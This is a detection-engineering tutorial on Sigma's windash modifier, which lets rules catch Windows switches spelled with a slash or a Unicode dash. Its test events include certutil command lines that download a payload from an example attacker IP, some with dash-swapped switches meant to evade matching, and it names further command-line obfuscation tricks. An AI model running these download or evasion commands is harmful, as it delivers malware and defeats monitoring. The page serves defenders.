---
icon: hunt
title: Windash switches
description: Match Windows switches written with a slash or a Unicode dash as well as a hyphen.
badges: ["windash", "filters"]
attack: ["T1027.010"]
---

Two command lines can look almost identical in a Windows process creation event, yet only one matches your rule. Sometimes the difference comes down to the character at the start of a switch.

The program may accept several spellings of that switch, while a query that searches the recorded text will only find the spellings it asks for. You can see the difference in the certutil events below and check which characters reach your own SIEM.

## Logs to collect

<LogsToCollect />

## Switches with many spellings

Windows passes a command line to a program as one string and leaves the program to interpret it. Many built-in tools accept `-`, `/` and several Unicode dashes in the same position. [Wietze Beukema's research](https://wietze.github.io/blog/windows-command-line-obfuscation) lists the binaries that accept these variants.

Compare the code points in the table, particularly for the dashes that look alike. Sigma's `windash` modifier expands a value to cover all five forms.

| Character | Code point | Example |
| --- | --- | --- |
| Hyphen-minus | U+002D | `certutil -urlcache` |
| Slash | U+002F | `certutil /urlcache` |
| En dash | U+2013 | `certutil –urlcache` |
| Em dash | U+2014 | `certutil —urlcache` |
| Horizontal bar | U+2015 | `certutil ―urlcache` |

The rule below writes its `certutil` switches with a hyphen, and four of the test events are the same download with a different switch character each time. It is a simplified [Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml) for [T1105](https://attack.mitre.org/techniques/T1105/).

```sigma live exercise focus="10-13"
title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil with hyphen switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker uses certutil with slash switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker swaps certutil hyphens for en dash characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker prefixes certutil switches with horizontal bar characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "A user dumps a downloaded root certificate with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -dump C:\\Users\\alice\\Downloads\\root.cer"}
]
```

The rule picks up the download with hyphens and correctly ignores the harmless certificate dump. Before reading on, try to make the other downloads match too by adding a single modifier to `CommandLine` in `selection_cli`.

## The `windash` fix

> [!SUCCESS]- Show the answer
> `CommandLine|windash|contains` writes each value once per switch character, so the two values in the rule become ten patterns in the converted query. That catches the attacks, and it also flags a deployment agent that runs `certutil -urlcache` against an internal server. An exclusion on the internal host name would let through the last test event, where an attacker appends that name to their own command, so you should key the exclusion on the parent process in a filter file instead.

```sigma live focus="10-13"
title: Certutil downloads a file
id: 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|windash|contains:
      - '-urlcache'
      - '-verifyctl'
  selection_url:
    CommandLine|contains: 'http'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil with hyphen switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker uses certutil with slash switches to download a payload", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe /urlcache /split /f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker swaps certutil hyphens for en dash characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe –urlcache –split –f http://203.0.113.7/p.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker prefixes certutil switches with horizontal bar characters to dodge matching", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe ―verifyctl ―f http://203.0.113.7/p.exe"},
  {"_expect": false, "_note": "A user dumps a downloaded root certificate with certutil", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil.exe -dump C:\\Users\\alice\\Downloads\\root.cer"},
  {"_expect": false, "_note": "The Contoso deploy agent downloads its update package with certutil from an internal host", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Program Files\\Contoso\\Deploy\\deploy-agent.exe", "CommandLine": "certutil.exe -urlcache -f http://deploy.contoso.com/pkg/agent-update.msi C:\\ProgramData\\Contoso\\agent-update.msi"},
  {"_expect": true, "_note": "An attacker appends the internal deploy host to a malicious URL as a decoy", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe /urlcache /f http://203.0.113.7/p.exe?deploy.contoso.com C:\\Users\\Public\\p.exe"}
]
```
```yaml filter focus="6-10"
title: Contoso deployment agent downloads
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 4b8f2d71-5c3e-4a6b-9e0d-7f1a2b3c4d5e # Certutil downloads a file
  selection:
    ParentImage: 'C:\Program Files\Contoso\Deploy\deploy-agent.exe'
  condition: not selection
```

The filter compares the full parent path, because writing to `C:\Program Files` needs administrator rights, while any user can drop a `deploy-agent.exe` in a download folder. Use `windash` on every Windows switch you write, even for tools you believe accept only one form, as the extra patterns are cheap. SigmaHQ does the same in its `certutil` rules for encoding, decoding and exporting.

> [!WARNING] A filter with one `windash` value and nothing else
> In `sigma-cli` with pySigma 2.5.0, `not filter` leaves the brackets out for Splunk, ES|QL, CrowdStrike, SentinelOne PowerQuery and ClickHouse. Splunk gets a query that excludes ` -q` and still alerts on ` /q`:
>
> ```spl
> NOT CommandLine="* -q*" OR CommandLine="* /q*"
> ```
>
> Add a second field to the filter, such as the parent image, and the brackets come back. The Studio and the queries on this site are already corrected.

## Tricks `windash` misses

`windash` only rewrites the switch's first character. Beukema's `analyse_obfuscation` tool tests four more tricks that defeat a `contains` match: character substitution (`reg eˣport`), character insertion (`wevtutil gࢯli`), quote insertion (`netsh ad"vfi"rewall`) and shorthands (`powershell /encod`). Before you ship a rule for a built-in tool, run its command line through [Invoke-ArgFuscator](https://github.com/wietze/Invoke-ArgFuscator) or ArgFuscator.net and see which variants still run. Shorter values absorb some of them. SigmaHQ's own [download rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml) matches `urlcache ` with a trailing space and no prefix, which survives every switch character. A quote inside the switch name still gets past it.

Pair `windash` with a rule on the odd characters themselves. An en dash in a `certutil` command line is rare. SigmaHQ's Unicode obfuscation rules list the em dash and the horizontal bar but not the en dash (U+2013), so the third test event on this page passes both. Add `–` to your copy of the threat-hunting rule. It covers any process, while the other one reads shells and script hosts and skips `certutil`.

## Testing the rule

You can check how your logs record the switch without needing a successful download. Point certutil at a port on your own machine where nothing listens. The connection will fail, but the process creation event should still contain the command line.

```powershell
certutil.exe /urlcache /f http://127.0.0.1:9/test.txt "$env:TEMP\test.txt"
```

Repeat the test with an en dash in place of the slash and compare the two events in your SIEM. If the en dash changed on the way, you'll need to account for the character your query sees.

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Potential CommandLine Obfuscation Using Unicode Characters From Suspicious Image](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_cli_obfuscation_unicode_img.yml) | SigmaHQ/sigma | Unicode dashes, slashes and modifier letters in cmd, PowerShell and script host command lines, at `high`, without the en dash |
| [Potential CommandLine Obfuscation Using Unicode Characters](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/process_creation/proc_creation_win_susp_cli_obfuscation_unicode.yml) | SigmaHQ/sigma | The same characters in any process, as a threat-hunting rule |
| [File Decoded From Base64/Hex Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_decode.yml) | SigmaHQ/sigma | `windash` on `-decode ` and `-decodehex `, each with a trailing space so one value can't match the other |
| [File Encoded To Base64 Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_encode.yml) | SigmaHQ/sigma | `windash` on `-encode`, the shortest form of the pattern |
| [Potential Commandline Obfuscation Using Escape Characters](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_cli_obfuscation_escape_char.yml) | SigmaHQ/sigma | Caret and quote insertion inside `http`, a trick `windash` can't absorb |
| [CertUtil Downloading Malicious Binaries](https://github.com/mbabinski/Sigma-Rules/blob/main/2024_RedCanary_ThreatDetectionReport/technique_ingress_tools_transfer_certutil_download.yml) | mbabinski/Sigma-Rules | Experimental. Matches `urlcache` and `split` with no prefix at all, so the switch character doesn't matter |

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [Wietze Beukema: Windows command-line obfuscation](https://wietze.github.io/blog/windows-command-line-obfuscation)
- [windows-command-line-obfuscation on GitHub](https://github.com/wietze/windows-command-line-obfuscation)
- [SigmaHQ: Suspicious Download Via Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml)
- [ATT&CK T1027.010: Command Obfuscation](https://attack.mitre.org/techniques/T1027/010/)
- [ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
- [Wietze Beukema: Invoke-ArgFuscator](https://github.com/wietze/Invoke-ArgFuscator)
- [ArgFuscator: Command-line obfuscation for system-native executables](https://argfuscator.net/)
- [Wietze Beukema: Bypassing detections with command-line obfuscation](https://www.wietzebeukema.nl/blog/bypassing-detections-with-command-line-obfuscation)
